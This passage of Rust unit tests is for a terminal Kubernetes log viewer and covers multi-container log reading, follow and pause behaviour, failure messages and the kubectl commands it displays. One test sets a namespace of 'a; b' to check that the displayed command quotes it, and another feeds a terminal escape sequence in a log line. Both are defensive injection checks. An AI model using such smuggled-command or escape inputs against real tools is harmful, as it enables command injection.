        app.pods_listed = true;
        app.pods = vec![kind_pod("demo", "web", "Running", Health::Fine)];
        let empty = screen(80, 24, &app).join("\n");
        assert!(empty.contains("╭─ Problems · 0 ─"));
        assert!(empty.contains("✓ Nothing needs attention · 1 pod running"));
        assert_eq!(
            screen(80, 24, &app)[22].trim_end().split("  ").next(),
            Some(" $ kubectl get pods -A")
        );
        app.pods_listed = false;
        app.pods_error = Some(Failure {
            kind: ApiFailure::Unreachable,
            text: "refused".into(),
        });
        assert!(
            screen(80, 24, &app)
                .join("\n")
                .contains("The pods could not be read.")
        );
    }

    fn fixture_pod(name: &str) -> k8s_openapi::api::core::v1::Pod {
        let path = format!(
            "{}/tests/fixtures/pods/{name}.json",
            env!("CARGO_MANIFEST_DIR")
        );
        k8s_openapi::serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap()
    }

    fn on_logs(names: &[&str], height: u16) -> App {
        let mut app = connected();
        app.tab = Tab::Pods;
        (app.width, app.height) = (120, height);
        for name in names {
            let pod = fixture_pod(name);
            app.pods.push(PodRow::from(&pod));
            app.pod_objs.push(pod);
        }
        app.pods.sort_by(|a, b| a.name.cmp(&b.name));
        app
    }

    fn press(app: &mut App, c: char) {
        use ratatui::crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
        crate::app::handle_key(app, KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
    }

    fn answer(app: &mut App, lines: &[&str]) {
        let mut buffer = crate::k8s::LogBuffer::default();
        lines.iter().for_each(|l| buffer.push(l));
        let id = app.log.as_ref().unwrap().id;
        crate::app::apply_log(app, id, crate::app::LogEvent::Lines(buffer));
        let sources = app.log.as_ref().unwrap().sources.iter().enumerate();
        let read = sources.filter(|(_, s)| **s == crate::app::SourceState::Reading);
        for source in Vec::from_iter(read.map(|(i, _)| i)) {
            crate::app::apply_log(app, id, crate::app::LogEvent::Over(source, Ok(())));
        }
        crate::app::apply_log(app, id, crate::app::LogEvent::End(Ok(())));
    }

    fn on_pod(containers: &[&str], height: u16) -> App {
        let mut app = on_logs(&[], height);
        set_pod(&mut app, containers);
        press(&mut app, 'l');
        app
    }

    fn set_pod(app: &mut App, containers: &[&str]) {
        let pod = crate::k8s::pod_of(containers);
        app.pods = vec![PodRow::from(&pod)];
        app.pod_objs = vec![pod];
    }

    const THREE: [&str; 3] = ["init setup 0", "web run", "sidecar run"];

    fn pick_all(app: &mut App) {
        keys(app, "cg");
        push(app, ratatui::crossterm::event::KeyCode::Enter);
    }

    #[test]
    fn the_first_row_of_the_container_list_reads_all_of_them() {
        let mut app = on_pod(&THREE, 24);
        press(&mut app, 'c');
        let text = screen(80, 24, &app).join("\n");
        assert!(text.contains("all containers"), "{text}");
        press(&mut app, 'g');
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        let title = &screen(80, 24, &app)[3];
        assert!(
            title.contains("Logs · lab/two · all 3 containers ─"),
            "{title}"
        );
    }

    // What a read asks for: each container, whether it is followed, and the lines of its first read.
    fn asked_all(app: &mut App) -> Vec<(String, bool, i64)> {
        let request = app.log_request.take().expect("a read");
        assert_eq!(request.id, app.log.as_ref().unwrap().id);
        let specs = std::iter::once(request.spec).chain(request.others);
        specs.map(|s| (s.container, s.follow, s.tail)).collect()
    }

    fn many(run: usize, wait: usize) -> Vec<String> {
        let run = (0..run).map(|i| format!("c{i} run"));
        run.chain((0..wait).map(|i| format!("w{i} wait"))).collect()
    }

    fn refs(texts: &[String]) -> Vec<&str> {
        texts.iter().map(String::as_str).collect()
    }

    fn all_text(app: &App) -> String {
        screen(120, 24, app).join("\n")
    }

    fn reset() -> crate::app::LogEvent {
        crate::app::LogEvent::End(Err(Failure {
            kind: ApiFailure::Other("reset".into()),
            text: "reset".into(),
        }))
    }

    #[test]
    fn all_containers_are_one_read_each_and_only_running_ones_are_followed() {
        let mut app = on_pod(&["init setup 0", "web run", "sidecar run", "late wait"], 24);
        app.log_request = None;
        pick_all(&mut app);
        let read = |name: &str, follow| (name.to_owned(), follow, 1000);
        let wanted = [
            read("setup", false),
            read("web", true),
            read("sidecar", true),
        ];
        assert_eq!(asked_all(&mut app), wanted);
        let text = all_text(&app);
        assert!(
            text.contains("Logs · lab/two · 3 of 4 containers ─"),
            "{text}"
        );
        assert!(
            text.contains("  ◌ reading the logs of 3 containers…  "),
            "{text}"
        );
        assert!(!text.contains("p previous run"));
        let sources = {
            press(&mut app, 'S');
            let request = app.log_request.take().unwrap();
            let specs = std::iter::once(request.spec).chain(request.others);
            specs.map(|s| (s.source, s.since)).collect::<Vec<_>>()
        };
        assert_eq!(sources, [(0, Some(300)), (1, Some(300)), (2, Some(300))]);
    }

    #[test]
    fn the_container_list_marks_all_and_goes_back_to_one() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let mut app = on_pod(&THREE, 24);
        pick_all(&mut app);
        feed(&mut app, crate::app::LogEvent::Lines(stamped("x", 1)));
        keys(&mut app, "TS");
        let old = app.log.as_ref().unwrap().id;
        press(&mut app, 'c');
        let row = |app: &App| {
            let rows = screen(80, 24, app);
            rows.into_iter().find(|r| r.contains("current")).unwrap()
        };
        assert!(row(&app).contains("▶all containers"), "{}", row(&app));
        app.log_request = None;
        keys(&mut app, "jj");
        push(&mut app, Enter);
        assert_eq!(asked_all(&mut app), [("web".to_owned(), true, 1000)]);
        let view = app.log.as_ref().unwrap();
        assert!(!view.all && view.stamps && view.window.seconds() == Some(300));
        crate::app::apply_log(
            &mut app,
            old,
            crate::app::LogEvent::Lines(lines_of("late", 1)),
        );
        assert!(!app.log.as_ref().unwrap().has_lines());
        press(&mut app, 'c');
        assert!(row(&app).contains("▶web"), "{}", row(&app));
        push(&mut app, Esc);
        pick_all(&mut app);
        let view = app.log.as_ref().unwrap();
        assert!(view.all && view.stamps && view.window.seconds() == Some(300));
        push(&mut app, Esc);
        press(&mut app, 'l');
        assert!(!app.log.as_ref().unwrap().all);
    }

    #[test]
    fn all_leaves_the_previous_run() {
        let mut app = on_pod(&THREE, 24);
        container_restarted(&mut app);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        keys(&mut app, "lp");
        assert!(app.log_request.take().unwrap().spec.previous);
        pick_all(&mut app);
        assert!(!app.log_request.take().unwrap().spec.previous);
        press(&mut app, 'p');
        assert!(app.log_request.is_none() && !app.log.as_ref().unwrap().previous);
    }

    #[test]
    fn up_to_ten_containers_are_read_at_once_those_that_wait_counted_too() {
        let mut app = on_pod(&refs(&many(8, 2)), 24);
        pick_all(&mut app);
        let asked = asked_all(&mut app);
        assert_eq!(asked.len(), 8);
        assert!(asked.iter().all(|(_, _, tail)| *tail == 500));
        let command = &screen(200, 24, &app)[22];
        assert!(command.contains("--tail=500"), "{command}");
        let mut app = on_pod(&refs(&many(9, 2)), 24);
        app.log_request = None;
        press(&mut app, 'c');
        let text = screen(80, 24, &app).join("\n");
        assert!(text.contains("more than 10 containers"), "{text}");
        press(&mut app, 'g');
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        let view = app.log.as_ref().unwrap();
        assert!(app.log_request.is_none() && !view.all && view.picker.is_some());
        let mut app = on_pod(&["web run"], 24);
        press(&mut app, 'c');
        assert!(app.log.as_ref().unwrap().picker.is_none());
    }

    #[test]
    fn the_command_of_all_containers_asks_kubectl_for_the_same() {
        let command = |app: &App| {
            let row = screen(200, 24, app)[22].replace("kubectl parity", "");
            row.trim().to_owned()
        };
        let mut app = on_pod(&refs(&many(6, 0)), 24);
        pick_all(&mut app);
        feed(&mut app, crate::app::LogEvent::Lines(stamped("x", 1)));
        assert_eq!(
            command(&app),
            "$ kubectl logs two -n lab --all-containers --prefix --tail=833 -f --max-log-requests=10"
        );
        press(&mut app, 'T');
        press(&mut app, 'S');
        assert_eq!(
            command(&app),
            "$ kubectl logs two -n lab --all-containers --prefix --timestamps --since=5m --tail=833 -f --max-log-requests=10"
        );
        let mut app = on_pod(&["init setup 1", "web wait"], 24);
        pick_all(&mut app);
        assert_eq!(
            command(&app),
            "$ kubectl logs two -n lab --all-containers --prefix --tail=1000 --ignore-errors"
        );
    }

    #[test]
    fn no_container_has_run_reads_nothing_until_it_is_picked_again() {
        let mut app = on_pod(&["init setup wait", "web wait", "sidecar wait"], 24);
        pick_all(&mut app);
        assert!(app.log_request.is_none());
        let rows = screen(160, 24, &app);
        let text = rows.join("\n");
        assert!(rows[3].contains("0 of 3 containers ") && rows[3].contains("○ not started"));
        assert!(
            text.contains("  None of the 3 containers of two has started yet.  "),
            "{text}"
        );
        assert!(text.contains("There is no log until a container runs."));
        assert!(text.contains("d describe shows why (events)."));
        for hint in ["f pause", "f follow", "/ search", "T time", "S time"] {
            assert!(!rows[23].contains(hint), "{}", rows[23]);
        }
        set_pod(&mut app, &["init setup run", "web wait", "sidecar wait"]);
        pick_all(&mut app);
        assert_eq!(asked_all(&mut app), [("setup".to_owned(), true, 1000)]);
        let text = all_text(&app);
        assert!(text.contains("reading the logs of 1 container…"), "{text}");
    }

    #[test]
    fn nothing_printed_by_any_container_is_said_of_all() {
        let mut app = on_pod(&THREE, 24);
        pick_all(&mut app);
        feed(&mut app, crate::app::LogEvent::Open);
        let says = |app: &App, wanted: &str| {
            let text = all_text(app);
            assert!(text.contains(&format!("  {wanted}  ")), "{text}");
        };
        says(&app, "None of the 3 containers has printed anything yet.");
        press(&mut app, 'S');
        feed(&mut app, crate::app::LogEvent::Open);
        says(
            &app,
            "None of the 3 containers has printed anything in the last 5m.",
        );
        let mut app = on_pod(&["a 0", "b 1"], 24);
        pick_all(&mut app);
        answer(&mut app, &[]);
        says(&app, "None of the 2 containers has printed anything.");
        assert!(all_text(&app).contains("○ ended"));
    }

    #[test]
    fn each_line_has_the_name_of_its_container_which_a_search_does_not_find() {
        let mut app = on_pod(
            &["init setup 0", "a-name-of-more-than-twenty run", "é run"],
            24,
        );
        pick_all(&mut app);
        let mut lines = crate::k8s::LogBuffer::default();
        for (source, text) in [(0, "done"), (1, "GET /"), (2, "ok"), (0, "")] {
            let at = Timestamp::new(1_798_539_300, 0).ok();
            lines.push_from(text, crate::k8s::Origin { at, source });
        }
        let long = "x".repeat(200);
        lines.push_from(
            &long,
            crate::k8s::Origin {
                at: None,
                source: 0,
            },
        );
        feed(&mut app, crate::app::LogEvent::Lines(lines));
        let body = body_of(&app);
        // The longest name is cut to 20 cells, 22 with its brackets.
        assert!(
            body[0].starts_with("│ [setup]                done "),
            "{body:#?}"
        );
        assert!(
            body[1].starts_with("│ [a-name-of-more-than…] GET / "),
            "{body:#?}"
        );
        assert!(
            body[2].starts_with("│ [é]                    ok "),
            "{body:#?}"
        );
        assert!(body[4].ends_with("x… │"), "{body:#?}");
        press(&mut app, 'T');
        let body = body_of(&app);
        assert!(body[0].starts_with("│ 2026-12-29T10:15:00Z [setup]                done "));
        assert!(body[4].ends_with("x… │"), "{body:#?}");
        keys(&mut app, "/setup");
        assert_eq!(prompt_row(&app), " / setup█   no match");
    }

    #[test]
    fn the_end_of_all_streams_says_what_the_pod_says() {
        let ended = |now: &[&str]| {
            let mut app = on_pod(&THREE, 24);
            pick_all(&mut app);
            answer(&mut app, &["x"]);
            app.log_request = None;
            set_pod(&mut app, now);
            app
        };
        let says = |app: &App, wanted: &str| {
            let text = all_text(app);
            assert!(text.contains(wanted), "{text}");
        };
        let stopped = ["init setup 0", "web 0", "sidecar 1"];
        let mut app = ended(&stopped);
        says(
            &app,
            "── stream ended: every container has stopped · r resume ──",
        );
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app).len(), 3);
        // Nothing is followed now, so its end is no news.
        answer(&mut app, &["x"]);
        assert!(!all_text(&app).contains("stream ended"));
        let dropped = "── stream ended: the connection to the API server dropped · r resume ──";
        says(&ended(&["init setup 0", "web 0", "sidecar run"]), dropped);
        let mut app = ended(&["init setup 0", "web 0", "sidecar run"]);
        container_restarted(&mut app);
        says(&app, "── stream ended: a container restarted · r resume ──");
        app.log.as_mut().unwrap().broke = true;
        says(&app, dropped);
        app.pod_objs.clear();
        says(&app, "── stream ended: the pod was deleted ──");
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
    }

    #[test]
    fn a_container_that_waits_after_a_crash_has_stopped() {
        let mut app = on_pod(&THREE, 24);
        pick_all(&mut app);
        answer(&mut app, &["x"]);
        set_pod(&mut app, &["init setup 0", "web wait", "sidecar 1"]);
        let dropped = "stream ended: the connection to the API server dropped";
        assert!(all_text(&app).contains(dropped), "it may never have run");
        let status = app.pod_objs[0].status.as_mut().unwrap();
        let web = &mut status.container_statuses.as_mut().unwrap()[0];
        web.last_state = Some(k8s_openapi::api::core::v1::ContainerState {
            terminated: Some(Default::default()),
            ..Default::default()
        });
        let text = all_text(&app);
        assert!(text.contains("every container has stopped"), "{text}");
    }

    #[test]
    fn a_pod_made_again_with_other_containers_is_read_as_it_is_now() {
        let mut app = on_pod(&["web run", "log run"], 24);
        keys(&mut app, "cj");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        pick_all(&mut app);
        answer(&mut app, &["x"]);
        set_pod(&mut app, &["init setup 0", "web run", "log run"]);
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app).len(), 3);
        assert!(all_text(&app).contains("· all 3 containers ─"));
        let view = app.log.as_ref().unwrap();
        assert_eq!(view.target().name, "log");
        answer(&mut app, &["x"]);
        set_pod(&mut app, &["web run"]);
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app), [("web".to_owned(), true, 1000)]);
        assert!(all_text(&app).contains("· container web ─"));
        // Too many of them to read at once: back to one.
        let mut app = on_pod(&["web run", "log run"], 24);
        pick_all(&mut app);
        set_pod(&mut app, &refs(&many(11, 0)));
        press(&mut app, 'S');
        assert_eq!(asked_all(&mut app), [("c0".to_owned(), true, 1000)]);
    }

    #[test]
    fn a_read_of_all_that_fails_without_a_line_shows_the_failure() {
        let mut app = on_pod(&THREE, 24);
        pick_all(&mut app);
        feed(&mut app, crate::app::LogEvent::Open);
        feed(&mut app, reset());
        let text = all_text(&app);
        assert!(text.contains("× Could not read the log: reset"), "{text}");
        assert!(text.contains("r try again"));
        app.log_request = None;
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app).len(), 3);
    }

    fn failure_of(kind: ApiFailure, text: &str) -> Result<(), Failure> {
        let text = text.into();
        Err(Failure { kind, text })
    }

    // All containers of a pod are read and each has printed a line; then those of `over` end.
    fn all_with(containers: &[&str], over: Vec<(usize, Result<(), Failure>)>) -> App {
        let mut app = on_pod(containers, 24);
        app.width = 80;
        pick_all(&mut app);
        app.log_request = None;
        feed(&mut app, crate::app::LogEvent::Open);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("x", 3)));
        for (source, result) in over {
            feed(&mut app, crate::app::LogEvent::Over(source, result));
        }
        app
    }

    // The closing line of an 80x24 screen, and whether the key line offers the log again.
    fn closing(app: &App) -> (String, bool) {
        let rows = screen(80, 24, app);
        let note = rows.iter().find(|r| r.starts_with("│ ── "));
        let note = note.map_or("", |r| r.trim_matches('│').trim());
        (note.to_owned(), rows[23].contains("r resume"))
    }

    #[test]
    fn a_container_that_is_over_is_named_while_the_others_go_on() {
        let one_over = || all_with(&THREE, vec![(0, Ok(())), (2, Ok(()))]);
        let line = |why: &str| format!("── sidecar ended: {why} · the others go on · r resume ──");
        let mut app = one_over();
        assert_eq!(closing(&app), (line("its connection dropped"), true));
        assert!(all_text(&app).contains("● following"));
        set_pod(&mut app, &["init setup 0", "web run", "sidecar 1"]);
        assert_eq!(closing(&app), (line("it exited with code 1"), true));
        let mut app = one_over();
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.container_statuses.as_mut().unwrap()[1].restart_count = 1;
        assert_eq!(closing(&app), (line("it restarted"), true));
        press(&mut app, '?');
        assert!(all_text(&app).contains("resume the log"));
    }

    #[test]
    fn a_container_that_had_finished_before_the_read_is_no_news() {
        let app = all_with(&THREE, vec![(0, Ok(()))]);
        assert_eq!(closing(&app), (String::new(), false));
    }

    #[test]
    fn a_failed_container_is_named_with_its_reason_and_a_403_is_not_asked_again() {
        let gone = "Get \"https://10.0.0.5:10250/x\": connection refused";
        let other = failure_of(ApiFailure::Other(gone.into()), gone);
        let app = all_with(&THREE, vec![(2, other)]);
        let line =
            "── the log of sidecar failed: connection refused · the others go on · r resume ──";
        assert!(all_text(&app).contains(line), "{}", all_text(&app));
        assert!(closing(&app).1);
        let mut app = all_with(
            &THREE,
            vec![(2, failure_of(ApiFailure::Denied, "forbidden"))],
        );
        let line = "── you may not read the log of sidecar (get pods/log) · the others go on ──";
        assert_eq!(closing(&app), (line.into(), false));
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
        // Too long for the row: the key line still has the key.
        let long = "x".repeat(200);
        let other = failure_of(ApiFailure::Other(long.clone()), &long);
        let app = all_with(&THREE, vec![(2, other)]);
        let (note, again) = closing(&app);
        assert!(note.ends_with("x…") && again, "{note}");
    }

    #[test]
    fn a_container_that_has_not_started_is_named_and_offered_once_it_has() {
        let waits = ["init setup 0", "web run", "sidecar wait"];
        let mut app = all_with(&waits, vec![(0, Ok(()))]);
        let line = "── sidecar has not started yet ──";
        assert_eq!(closing(&app), (line.into(), false));
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
        set_pod(&mut app, &THREE);
        let line = "── sidecar has started · r resume ──";
        assert_eq!(closing(&app), (line.into(), true));
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app).len(), 3);
        // The same when the others are over and none of them was followed.
        let mut app = all_with(&["init setup 1", "web wait"], vec![(0, Ok(()))]);
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        let line = "── web has not started yet ──";
        assert_eq!(closing(&app), (line.into(), false));
        set_pod(&mut app, &["init setup 0", "web run"]);
        assert!(closing(&app).1);
        // And when none had: there is no closing line then, only the key.
        let mut app = on_pod(&["web wait", "sidecar wait"], 24);
        pick_all(&mut app);
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
        set_pod(&mut app, &["web run", "sidecar wait"]);
        assert!(closing(&app).1);
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app), [("web".to_owned(), true, 1000)]);
    }

    #[test]
    fn of_several_containers_the_failed_one_is_named_and_the_rest_counted() {
        let four = [
            "init setup 0",
            "late wait",
            "web run",
            "sidecar run",
            "go run",
        ];
        let denied = failure_of(ApiFailure::Denied, "no");
        let app = all_with(&four, vec![(2, Ok(())), (3, denied)]);
        let line = "── you may not read the log of sidecar (get pods/log) · the others go on · 2 more · r resume ──";
        assert!(all_text(&app).contains(line) && closing(&app).1);
        let app = all_with(&four, vec![(2, Ok(())), (3, Ok(()))]);
        let line = "── late has not started yet · 2 more · r resume ──";
        assert_eq!(closing(&app), (line.into(), true));
    }

    #[test]
    fn the_end_of_all_says_when_some_failed() {
        let end = |over: Vec<(usize, Result<(), Failure>)>, now: &[&str]| {
            let mut app = all_with(&THREE, over);
            feed(&mut app, crate::app::LogEvent::End(Ok(())));
            set_pod(&mut app, now);
            app
        };
        let stopped = ["init setup 0", "web 0", "sidecar 1"];
        let denied = || failure_of(ApiFailure::Denied, "no");
        let mut app = end(vec![(0, Ok(())), (1, Ok(())), (2, denied())], &stopped);
        let line =
            "── stream ended: the log of sidecar failed, the others have stopped · r resume ──";
        assert!(all_text(&app).contains(line), "{}", all_text(&app));
        assert!(all_text(&app).contains("○ ended") && closing(&app).1);
        press(&mut app, 'r');
        assert_eq!(asked_all(&mut app).len(), 3);
        let over = vec![(0, denied()), (1, Ok(())), (2, denied())];
        let text = all_text(&end(over, &stopped));
        let line = "the logs of 2 containers failed, the others have stopped · r resume ──";
        assert!(text.contains(line), "{text}");
        // One still runs, so it has not stopped.
        let app = end(vec![(0, Ok(())), (1, Ok(())), (2, denied())], &THREE);
        let dropped = "── stream ended: the connection to the API server dropped · r resume ──";
        assert_eq!(closing(&app), (dropped.into(), true));
    }

    #[test]
    fn a_deleted_pod_has_one_closing_line_also_while_a_stream_is_open() {
        let mut app = all_with(&THREE, vec![(2, Ok(()))]);
        app.pod_objs.clear();
        let line = "── stream ended: the pod was deleted ──";
        assert_eq!(closing(&app), (line.into(), false));
        press(&mut app, 'r');
        assert!(app.log_request.is_none());
    }

    #[test]
    fn the_closing_line_is_no_line_of_the_log() {
        let mut app = all_with(&THREE, vec![(0, Ok(()))]);
        let view = |app: &App| app.log.as_ref().unwrap().shown_len();
        assert_eq!(view(&app), 3);
        let fake = "── sidecar ended: its connection dropped · the others go on · r resume ──";
        let mut lines = crate::k8s::LogBuffer::default();
        lines.push_from(
            fake,
            crate::k8s::Origin {
                at: None,
                source: 1,
            },
        );
        feed(&mut app, crate::app::LogEvent::Lines(lines));
        assert_eq!(view(&app), 4);
        feed(&mut app, crate::app::LogEvent::Over(2, Ok(())));
        assert_eq!(view(&app), 5);
        let rows = screen(120, 24, &app);
        let at = |start: &str| rows.iter().position(|r| r.starts_with(start)).unwrap();
        let (log, real) = (at("│ [web]     ── sidecar"), at("│ ── sidecar"));
        assert_eq!(log + 1, real);
        press(&mut app, 'r');
        let sources = &app.log.as_ref().unwrap().sources;
        assert_eq!(*sources, vec![crate::app::SourceState::Reading; 3]);
        assert_eq!(view(&app), 0);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("x", 3)));
        assert_eq!(view(&app), 3);
    }

    #[test]
    fn a_closing_line_does_not_move_a_paused_window() {
        let mut app = all_with(&THREE, Vec::new());
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        keys(&mut app, "kkk");
        let first = body_of(&app)[0].clone();
        feed(&mut app, crate::app::LogEvent::Over(2, Ok(())));
        assert_eq!(body_of(&app)[0], first);
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        assert_eq!(body_of(&app)[0], first);
        press(&mut app, 'G');
        assert!(closing(&app).0.starts_with("── stream ended"));
    }

    #[test]
    fn a_closing_line_stands_instead_of_the_text_of_an_empty_log() {
        let mut app = on_pod(&THREE, 24);
        pick_all(&mut app);
        feed(&mut app, crate::app::LogEvent::Open);
        assert!(all_text(&app).contains("has printed anything"));
        feed(&mut app, crate::app::LogEvent::Over(2, Ok(())));
        let text = all_text(&app);
        assert!(text.contains("── sidecar ended") && !text.contains("has printed anything"));
    }

    #[test]
    fn a_container_that_is_picked_leaves_the_states_of_all_behind() {
        let mut app = all_with(&THREE, vec![(2, Ok(()))]);
        assert_eq!(app.log.as_ref().unwrap().sources.len(), 3);
        keys(&mut app, "cjj");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert!(app.log.as_ref().unwrap().sources.is_empty());
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("x", 3)));
        feed(&mut app, crate::app::LogEvent::Over(2, Ok(())));
        assert_eq!(app.log.as_ref().unwrap().shown_len(), 3);
        assert_eq!(closing(&app), (String::new(), false));
    }

    #[test]
    fn the_shell_has_no_row_for_all_containers() {
        let mut app = on_logs(&[], 24);
        set_pod(&mut app, &THREE);
        app.shell_pick = Some(crate::app::ShellPick {
            namespace: "lab".into(),
            pod: "two".into(),
            uid: "u".into(),
            targets: crate::k8s::log_targets(&app.pod_objs[0]),
            at: 0,
        });
        let text = screen(80, 24, &app).join("\n");
        assert!(
            text.contains("sidecar") && !text.contains("all containers"),
            "{text}"
        );
    }

    #[test]
    fn a_log_that_never_opened_shows_its_failure_not_a_dropped_connection() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'l');
        let id = app.log.as_ref().unwrap().id;
        let denied = Failure {
            kind: ApiFailure::Denied,
            text: "pods/log is forbidden".into(),
        };
        crate::app::apply_log(
            &mut app,
            id,
            crate::app::LogEvent::Lines(crate::k8s::LogBuffer::default()),
        );
        crate::app::apply_log(&mut app, id, crate::app::LogEvent::End(Err(denied)));
        let view = app.log.as_ref().unwrap();
        assert!(matches!(view.state, crate::app::LogState::Failed(_)));
        assert!(!view.broke);
    }

    #[test]
    fn a_namespace_cannot_add_a_command_to_the_check_of_a_denied_log() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'l');
        let view = app.log.as_mut().unwrap();
        view.namespace = "a; b".into();
        view.state = crate::app::LogState::Failed(Failure {
            kind: ApiFailure::Denied,
            text: "pods/log is forbidden".into(),
        });
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("can-i get pods/log -n 'a; b'"), "{text}");
    }

    #[test]
    fn a_long_check_of_a_denied_log_keeps_off_the_frame() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        let denied = broken(ApiFailure::Denied, "no");
        app.log.as_mut().unwrap().state = crate::app::LogState::Failed(denied);
        app.kubeconfig = Some(format!("/{}", "d".repeat(200)).into());
        app.raw_context = "dev".into();
        let rows = screen(80, 24, &app);
        let path: Vec<_> = rows[..21].iter().filter(|r| r.contains("ddd")).collect();
        assert!(path.len() > 2, "{rows:#?}");
        for row in path {
            assert!(row.starts_with("│ ") && row.ends_with(" │"), "{row}");
        }
    }

    #[test]
    fn l_opens_the_log_of_the_default_container_and_asks_for_it_once() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'l');
        let request = app.log_request.take().unwrap();
        assert_eq!(
            (request.spec.namespace.as_str(), request.spec.pod.as_str()),
            ("lab", "crash")
        );
        assert!(!request.spec.previous);
        answer(&mut app, &["starting", "boom\x1b[2J"]);
        let rows = screen(120, 36, &app);
        assert!(
            rows[3].starts_with("╭─ Logs · lab/crash · container "),
            "{}",
            rows[3]
        );
        assert!(rows[3].contains("○ ended") || rows[3].contains("● following"));
        assert!(rows[4].contains("starting") && rows[5].contains("boom[2J"));
        assert!(rows[35].contains("p previous run"));
        assert!(rows[34].contains("--tail=1000"));
        press(&mut app, 'p');
        assert!(app.log_request.take().unwrap().spec.previous);
        assert!(screen(80, 24, &app)[3].contains("previous run"));
        crate::app::handle_key(
            &mut app,
            ratatui::crossterm::event::KeyEvent::from(ratatui::crossterm::event::KeyCode::Esc),
        );
        assert!(app.log.is_none());
    }

    fn lines_of(prefix: &str, n: usize) -> crate::k8s::LogBuffer {
        let mut b = crate::k8s::LogBuffer::default();
        (0..n).for_each(|i| b.push(&format!("{prefix} {i}")));
        b
    }

    fn feed(app: &mut App, event: crate::app::LogEvent) {
        let id = app.log.as_ref().unwrap().id;
        crate::app::apply_log(app, id, event);
    }

    fn following(height: u16) -> App {
        let mut app = on_logs(&["web"], height);
        press(&mut app, 'l');
        let request = app.log_request.take().unwrap();
        assert!(request.spec.follow);
        feed(&mut app, crate::app::LogEvent::Open);
        app
    }

    #[test]
    fn a_running_container_is_followed_and_the_command_says_so() {
        let mut app = following(24);
        let rows = screen(120, 36, &app);
        assert!(rows[3].contains("● following"), "{}", rows[3]);
        assert!(rows[34].contains("--tail=1000 -f"), "{}", rows[34]);
        assert!(rows[35].contains("f pause"));
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 40)));
        let rows = screen(80, 24, &app);
        assert!(rows[19].contains("tick 39"), "{}", rows[19]);
    }

    #[test]
    fn scrolling_up_pauses_and_new_lines_do_not_move_the_window() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 40)));
        press(&mut app, 'k');
        assert!(screen(80, 24, &app)[3].contains("○ paused"));
        // The last column is the scrollbar, which moves with the buffer.
        let body = |app: &App| {
            let rows = screen(80, 24, app);
            rows[4..20]
                .iter()
                .map(|r| r.chars().take(78).collect())
                .collect::<Vec<String>>()
        };
        let before = body(&app);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 5)));
        assert_eq!(body(&app), before);
        assert!(screen(80, 24, &app)[23].contains("f follow"));
        press(&mut app, 'G');
        let rows = screen(80, 24, &app);
        assert!(rows[3].contains("● following") && rows[19].contains("new 4"));
        press(&mut app, 'f');
        assert!(screen(80, 24, &app)[3].contains("○ paused"));
        press(&mut app, 'f');
        assert!(screen(80, 24, &app)[3].contains("● following"));
    }

    #[test]
    fn a_paused_window_does_not_move_when_the_full_buffer_drops_old_lines() {
        let mut app = following(24);
        feed(
            &mut app,
            crate::app::LogEvent::Lines(lines_of("tick", 5000)),
        );
        press(&mut app, 'k');
        let body = |app: &App| {
            let rows = screen(80, 24, app);
            rows[4..20]
                .iter()
                .map(|r| r.chars().take(78).collect())
                .collect::<Vec<String>>()
        };
        let before = body(&app);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("new", 7)));
        assert_eq!(body(&app), before);
    }

    #[test]
    fn a_log_that_fits_does_not_pause_when_k_is_pressed() {
        let mut app = following(36);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 3)));
        press(&mut app, 'k');
        assert!(screen(80, 36, &app)[3].contains("● following"));
    }

    fn container_restarted(app: &mut App) {
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.container_statuses.as_mut().unwrap()[0].restart_count = 1;
    }

    fn last_run_exited(app: &mut App, exit_code: i32) {
        let status = app.pod_objs[0].status.as_mut().unwrap();
        let web = &mut status.container_statuses.as_mut().unwrap()[0];
        let ended = k8s_openapi::api::core::v1::ContainerStateTerminated {
            exit_code,
            ..Default::default()
        };
        web.last_state = Some(k8s_openapi::api::core::v1::ContainerState {
            terminated: Some(ended),
            ..Default::default()
        });
    }

    #[test]
    fn only_a_stopped_container_without_a_line_is_said_to_have_exited() {
        let empty = |container: &str| {
            let mut app = on_logs(&[], 24);
            set_pod(&mut app, &[container]);
            container_restarted(&mut app);
            last_run_exited(&mut app, 255);
            press(&mut app, 'l');
            let running = app.log_request.take().unwrap().spec.follow;
            if running {
                feed(&mut app, crate::app::LogEvent::Open);
            } else {
                answer(&mut app, &[]);
            }
            all_text(&app)
        };
        let text = empty("web wait");
        let wanted = "web has printed nothing in its last run (exit code 255).";
        assert!(text.contains(wanted), "in back-off: {text}");
